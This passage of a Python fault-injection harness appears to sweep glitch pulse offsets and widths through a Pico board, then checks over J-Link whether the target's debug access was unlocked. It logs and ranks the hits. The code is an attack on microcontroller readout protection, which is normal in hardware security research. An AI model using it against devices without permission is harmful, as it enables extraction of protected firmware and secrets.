            print("[charapp] Top %d %ss by %s count:" % (n, label, by))
            print("  %-4s %-11s %-6s %-6s %-6s %-7s %-8s %-7s %-6s %-6s %-7s %-7s"
                  % ("Rank", label.capitalize()+" (ns)", "Samp", "Shots",
                     "SKIP_1", "SKIP_FEW", "SKIP_MANY", "CORRUPT",
                     "WEDGE", "CRASH", "NORMAL", "SKIP_1%"))
            print("  " + "-" * 95)
            top = ranked[:n]
            for i, (k, c) in enumerate(top):
                total = c.get("TOTAL", 0) or 1
                print("  %-4d %-11d %-6d %-6d %-6d %-7d %-8d %-7d %-6d %-6d %-7d %6.1f%%"
                      % (i+1, k*4, k, c.get("TOTAL",0),
                         c.get("SKIP_1",0), c.get("SKIP_FEW",0),
                         c.get("SKIP_MANY",0), c.get("CORRUPT",0),
                         c.get("WEDGE",0), c.get("CRASH",0),
                         c.get("NORMAL",0),
                         100.0 * c.get("SKIP_1",0) / total))
            return [(k, c) for k, c in top]

        top_offs   = _rank(per_off, "offset", n=5, by="SKIP_1")
        top_widths = _rank(per_wid, "width",  n=5, by="SKIP_1")

        # ---- summary sidecar CSV --------------------------------------------
        sum_path = args.csv.rsplit(".", 1)[0] + "_summary.csv"
        with open(sum_path, "w", newline="") as sfh:
            sw = csv.writer(sfh)
            sw.writerow(["axis", "rank", "key_ns", "key_samp", "shots",
                         "SKIP_1", "SKIP_FEW", "SKIP_MANY", "CORRUPT",
                         "WEDGE", "CRASH", "NORMAL",
                         "NO_TRIGGER", "READ_FAIL",
                         "skip1_pct", "any_skip_pct"])
            def _row(axis, rank, k, c):
                total = c.get("TOTAL", 0) or 1
                any_skip = (c.get("SKIP_1",0) + c.get("SKIP_FEW",0)
                            + c.get("SKIP_MANY",0) + c.get("CORRUPT",0))
                return [axis, rank, k*4, k, c.get("TOTAL",0),
                        c.get("SKIP_1",0), c.get("SKIP_FEW",0),
                        c.get("SKIP_MANY",0), c.get("CORRUPT",0),
                        c.get("WEDGE",0), c.get("CRASH",0),
                        c.get("NORMAL",0), c.get("NO_TRIGGER",0),
                        c.get("READ_FAIL",0),
                        "%.1f" % (100.0 * c.get("SKIP_1",0) / total),
                        "%.1f" % (100.0 * any_skip         / total)]
            for rank, (k, c) in enumerate(top_offs,   1): sw.writerow(_row("offset", rank, k, c))
            for rank, (k, c) in enumerate(top_widths, 1): sw.writerow(_row("width",  rank, k, c))
        print()
        print("[charapp] summary CSV -> %s" % sum_path)
        return

    cls = None
    if not args.no_jlink:
        cls = Classifier(args.device, args.speed, args.jlink_serial)
        cls.open()
        print("[jlink] open, probing baseline (no glitch)...")
        pico.reset(); time.sleep(0.02)
        base = cls.classify()
        print("[jlink] baseline: BOOTSTA=%s ahb_live=%s idr=%s flash0=%s" %
              (bname(base["bootsta"]), base["ahb_live"],
               hex(base["ahb_idr"]) if base["ahb_idr"] else None,
               hex(base["flash0"]) if base["flash0"] else None))

    wsamp = ns_to_samp(args.width_ns)
    gap   = ns_to_samp(args.dual_gap_ns)
    fh = open(args.csv, "w", newline="")
    wr = csv.writer(fh)
    wr.writerow(["offset_ns","offset_samp","shot","bootsta","bootsta_name",
                 "ahb_live","ahb_idr","flash0","devstatus","probe_ok"])
    fh.flush()

    hits = 0
    recoveries = 0
    off_ns = args.start_ns
    try:
        while off_ns <= args.stop_ns:
            osamp = ns_to_samp(off_ns)
            pulses = [(osamp, wsamp)]
            if gap > 0:
                pulses.append((osamp + gap, wsamp))
            pico.set_pulses(pulses)
            for shot in range(args.repeat):
                pico.fire(power_cycle=args.power_cycle)
                # the fire does an nRST (and maybe POR) reset, which desyncs SWD
                # on this chip -> re-init the DP before reading. The DP line reset
                # re-syncs SWD but does NOT reset the core, so a hit still survives.
                if cls is not None:
                    cls.invalidate()
                time.sleep(args.settle_ms / 1000.0)  # let the target finish booting
                if cls is None:
                    wr.writerow([f"{off_ns:.0f}", osamp, shot, "", "", "", "", "", "", ""])
                    continue
                r = cls.classify()
                wr.writerow([f"{off_ns:.0f}", osamp, shot,
                             "" if r["bootsta"] is None else r["bootsta"],
                             bname(r["bootsta"]), int(r["ahb_live"]),
                             "" if r["ahb_idr"] is None else hex(r["ahb_idr"]),
                             "" if r["flash0"] is None else hex(r["flash0"]),
                             "" if r["devstatus"] is None else hex(r["devstatus"]),
                             int(r["ok"])])
                if r["ahb_live"]:
                    hits += 1
                    print("[HIT] off=%.0fns samp=%d shot=%d  BOOTSTA=%s idr=%s flash0=%s" %
                          (off_ns, osamp, shot, bname(r["bootsta"]),
                           hex(r["ahb_idr"]) if r["ahb_idr"] else None,
                           hex(r["flash0"]) if r["flash0"] else None))
                    if args.stop_on_hit:
                        fh.flush(); return
                elif not args.power_cycle and is_crash(r):
                    # healthy shots stay on the fast nRST-only path; only POR
                    # (and re-init the DP) when a shot actually wedged the core.
                    recoveries += 1
                    if not recover(pico, cls):
                        print("[fatal] target won't recover; stopping at off=%.0fns" % off_ns)
                        fh.flush(); return
            fh.flush()
            # light progress line
            if int(off_ns) % 1000 < args.step_ns:
                print("  ... off=%.0fns  hits=%d" % (off_ns, hits))
            off_ns += args.step_ns
    except KeyboardInterrupt:
        print("\n[abort] user interrupt")
    finally:
        print("[done] hits=%d  recoveries=%d  csv=%s" % (hits, recoveries, args.csv))
        fh.close()
        if cls: cls.close()
        pico.idle(); pico.close()

if __name__ == "__main__":
    main()
